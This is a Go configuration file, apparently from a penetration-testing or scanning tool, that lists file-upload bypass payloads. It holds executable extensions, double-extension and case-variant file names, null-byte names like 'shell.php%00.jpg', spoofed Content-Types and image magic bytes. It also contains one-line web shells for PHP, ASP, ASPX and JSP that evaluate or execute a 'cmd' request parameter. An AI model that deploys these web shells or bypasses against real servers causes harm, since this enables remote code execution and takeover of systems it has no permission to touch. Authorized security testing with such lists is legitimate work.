// Package config: upload.go 文件上传绕过扩展名与 Payload。
package config

// UploadBypassExtensions 文件上传绕过扩展名
var UploadBypassExtensions = []string{
	".php",
	".php3",
	".php4",
	".php5",
	".php7",
	".phtml",
	".pht",
	".phar",
	".phps",
	".asp",
	".aspx",
	".asa",
	".cer",
	".ashx",
	".asmx",
	".jsp",
	".jspx",
	".jsw",
	".jsv",
	".jspf",
	".war",
	".exe",
	".cgi",
	".pl",
	".py",
	".rb",
	".sh",
	".htaccess",
	".user.ini",
}

// UploadBypassDoubleExtensions 双扩展名绕过
var UploadBypassDoubleExtensions = []string{
	"shell.php.jpg",
	"shell.php.png",
	"shell.php.gif",
	"shell.asp.jpg",
	"shell.aspx.png",
	"shell.jsp.gif",
	"shell.jpg.php",
	"shell.png.php",
}

// UploadBypassCaseExtensions 大小写绕过
var UploadBypassCaseExtensions = []string{
	".PHP",
	".Php",
	".pHp",
	".ASP",
	".Asp",
	".JSP",
	".Jsp",
}

// UploadBypassNullBytes 空字节绕过
var UploadBypassNullBytes = []string{
	"shell.php%00.jpg",
	"shell.php\x00.jpg",
	"shell.php%00",
}

// UploadBypassContentTypes Content-Type 绕过
var UploadBypassContentTypes = []string{
	"image/jpeg",
	"image/png",
	"image/gif",
	"application/octet-stream",
	"text/plain",
}

// UploadWebShellContent 常见 Web Shell 内容
var UploadWebShellContent = map[string]string{
	"php":  "<?php @eval($_POST['cmd']); ?>",
	"asp":  "<%eval request(\"cmd\")%>",
	"aspx": "<%@ Page Language=\"Jscript\"%><%Response.Write(eval(Request.Item[\"cmd\"],\"unsafe\"));%>",
	"jsp":  "<%Runtime.getRuntime().exec(request.getParameter(\"cmd\"));%>",
}

// UploadMagicBytes 文件魔数
var UploadMagicBytes = map[string][]byte{
	"jpg":  {0xFF, 0xD8, 0xFF, 0xE0},
	"png":  {0x89, 0x50, 0x4E, 0x47},
	"gif":  {0x47, 0x49, 0x46, 0x38},
	"bmp":  {0x42, 0x4D},
}
